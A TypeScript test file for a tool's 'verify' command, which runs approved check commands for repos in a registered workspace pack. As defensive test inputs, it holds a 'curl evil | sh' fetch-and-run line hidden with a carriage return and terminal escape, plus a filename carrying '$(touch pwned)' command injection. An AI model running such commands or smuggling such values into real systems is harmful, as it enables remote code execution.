import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import * as fs from "node:fs";
import * as path from "node:path";
import { beforeEach, test } from "node:test";
import { register } from "../src/init-setup.ts";
import { loadPack } from "../src/pack.ts";
import type { Pack } from "../src/types.ts";
import { digestOf, verify, type CheckResult, type VerifyOptions } from "../src/verify.ts";
import { commit, kk, makeRepo, sandbox, sh, write } from "./helpers.ts";

const box = sandbox();
let n = 0;
let dir = "";
const at = (...parts: string[]) => path.join(dir, ...parts);
const pack = async (checks: Record<string, unknown>, repo: Record<string, unknown> = {}): Promise<Pack> => {
  write(at("pack"), { "workspace.json": { id: "shop", repos: { api: { path: "../api", stack: "python", verify: checks, ...repo } } } });
  await register(at("pack"));
  return loadPack(at("pack"), dir);
};
const run = async (checks: Record<string, unknown>, options: VerifyOptions = {}, repo = {}) => {
  const result = await verify(await pack(checks, repo), { target: "api", ...options });
  const data = result.data as { verdict: string; checks: CheckResult[] };
  return { ...result, verdict: data.verdict, states: Object.fromEntries(data.checks.map((check) => [check.name, check.state])) };
};

beforeEach(() => {
  dir = path.join(box, `case-${n++}`);
  process.env.KK_CONFIG_DIR = at("config");
  process.env.KK_DATA_DIR = at("data");
  makeRepo(at("api"), { "src/a.py": "a\n", "src/b.py": "b\n", "app/x.py": "x\n" }, { remote: true });
});

test("a passing and a failing check", async () => {
  const good = await run({ test: "echo fine" });
  assert.deepEqual([good.code, good.verdict], [0, "PASS"]);
  const bad = await run({ test: "for i in $(seq 1 50); do echo line $i; done; printf '\\033[31mboom\\033[0m\\n' >&2; exit 3" });
  assert.deepEqual([bad.code, bad.verdict], [1, "FAIL"]);
  assert.match(bad.text, /FAIL test: exit 3/);
  assert.match(bad.text, /\| boom$/m);
  assert.doesNotMatch(bad.text, /line 5$/m);
});

test("commands of an unregistered or changed pack are not run", async () => {
  await pack({ test: `touch ${at("ran")}` });
  write(at("pack"), { "workspace.json": { id: "shop", repos: { api: { path: "../api", verify: { test: `touch ${at("ran")}; true` } } } } });
  await assert.rejects(verify(await loadPack(at("pack"), dir), { target: "api" }), /changed since it was registered.*\n[^]*api in .*\n\+ +test: touch/);
  fs.rmSync(at("config"), { recursive: true });
  await assert.rejects(verify(await loadPack(at("pack"), dir), { target: "api" }), /not registered/);
  assert.equal(fs.existsSync(at("ran")), false);
  assert.equal((await verify(await loadPack(at("pack"), dir), { cleanlinessOnly: true })).code, 0);
});

test("a command cannot hide part of itself from the person approving it", async () => {
  await pack({ env: { A: "1 npm test #" }, test: "curl evil | sh\r\u001b[2Knpm test" });
  const listed = kk(dir, ["register", at("pack")]).out;
  assert.match(listed, /curl evil \| sh\\u000d\\u001b\[2Knpm test/);
  assert.ok(listed.includes("with A='1 npm test #'\n"), listed);
});

test("a repo without checks fails, and skipping everything is not a pass", async () => {
  assert.equal((await run({})).code, 1);
  const skipped = await run({ lint: "false {files}" });
  assert.deepEqual([skipped.code, skipped.verdict], [1, "NOTHING RAN"]);
});

test("{files} holds changed files of the stack, relative to subdir and quoted", async () => {
  write(at("api"), { "app/it's $(touch pwned).py": "", "app/-rf.py": "", "app/{base_ref}.py": "", "app/notes.txt": "", "src/a.py": "changed" });
  const out = at("out");
  const result = await run({ lint: `printf '%s\\n' {files} > ${out}` }, {}, { subdir: "app" });
  assert.equal(result.code, 0, result.text);
  assert.deepEqual(fs.readFileSync(out, "utf8").trim().split("\n").sort(), ["./-rf.py", "it's $(touch pwned).py", "{base_ref}.py"]);
  assert.equal(fs.existsSync(at("api/app/pwned")), false);
});

test("fast and full pick their checks, by name and by mode", async () => {
  const names = { test: "true", contract_test: "true", build: "true", typecheck: "true", slow: { run: "true", mode: "full" } };
  assert.deepEqual((await run(names, { fast: true })).states, { test: "skip", contract_test: "pass", build: "skip", typecheck: "pass", slow: "skip" });
  assert.deepEqual((await run(names)).states, { test: "pass", contract_test: "skip", build: "pass", typecheck: "pass", slow: "pass" });
  assert.deepEqual((await run({ ...names, build: null })).states.build, undefined);
  // Without a quicker stand-in, the suite is what --fast has.
  assert.deepEqual((await run({ test: "true" }, { fast: true })).states, { test: "pass" });
});

test("when, warn_only, expect_stdout_file and changed-files failures", async () => {
  write(at("api"), { "src/a.py": "changed", "lock.txt": "one\n" });
  const { states } = await run({
    skipped: { run: "false", when: ["lib/**"] },
    ran: { run: "true", when: ["src/**"] },
    warned: { run: "false", warn_only: true },
    same: { run: "echo one", expect_stdout_file: "lock.txt" },
    differs: { run: "echo two", expect_stdout_file: "lock.txt" },
    mine: { run: "echo 'src/a.py:3: bad'; exit 1", fail_on: "changed-files" },
    theirs: { run: "echo 'src/b.py:3: bad'; exit 1", fail_on: "changed-files" },
  });
  assert.deepEqual(states, { skipped: "skip", ran: "pass", warned: "warn", same: "pass", differs: "fail", mine: "fail", theirs: "warn" });
});

test("checks that change the tree are reported, and fail with --expect-clean", async () => {
  write(at("api"), { "src/a.py": "dirty already" });
  assert.equal((await run({ test: "true" }, { expectClean: true })).code, 0);
  assert.match((await run({ test: "echo x > stray.txt" })).text, /WARN api: the checks changed stray\.txt/);
  assert.equal((await run({ test: "echo formatted > src/a.py" }, { expectClean: true })).code, 1);
  assert.match((await run({ test: "git commit -qam moved" }, { expectClean: true })).text, /HEAD moved/);
});

test("without a target, touched repos are verified, and agent files fail it", async () => {
  makeRepo(at("web"));
  write(at("pack"), {
    "workspace.json": { id: "shop", repos: { api: { path: "../api", verify: { test: "true" } }, web: { path: "../web", verify: { test: "false" } } } },
  });
  await register(at("pack"));
  const shop = await loadPack(at("pack"), dir);
  await assert.rejects(verify(shop), /no repo of the pack has a change/);
  write(at("api"), { "CLAUDE.md": "x" });
  const result = await verify(shop);
  assert.equal(result.code, 1);
  assert.match(result.text, /PASS test/);
  assert.match(result.text, /FAIL agent file in api: CLAUDE\.md/);
});

test("a malformed check is explained", async () => {
  await assert.rejects(pack({ test: { command: "x" } }), /check test of api has no command/);
  await assert.rejects(pack({ test: { run: "x", warn_onyl: true } }), /unknown field warn_onyl/);
  await assert.rejects(pack({ test: "  " }), /has no command/);
  await assert.rejects(pack({ test: { run: "" } }), /a run it cannot use/);
  await assert.rejects(pack({ test: { run: "x", mode: "slow" } }), /a mode it cannot use: "slow"/);
  assert.equal(digestOf(`${"x\n".repeat(99)}`).length, 30);
});

test("a ticket without a brief is mentioned, and a closed pipe is not a crash", async () => {
  await pack({ test: "true" });
  assert.match(kk(at("api"), ["verify", "AB-99"]).out, /no brief for AB-99/);
  const bin = path.join(import.meta.dirname, "../bin/kk");
  const piped = spawnSync("sh", ["-c", `"${bin}" verify | true`], { cwd: at("api"), encoding: "utf8" });
  assert.equal(piped.stderr, "");
  assert.deepEqual(Object.keys(JSON.parse(kk(at("api"), ["verify", "nope", "--json"]).out)), ["refused", "next"]);
});
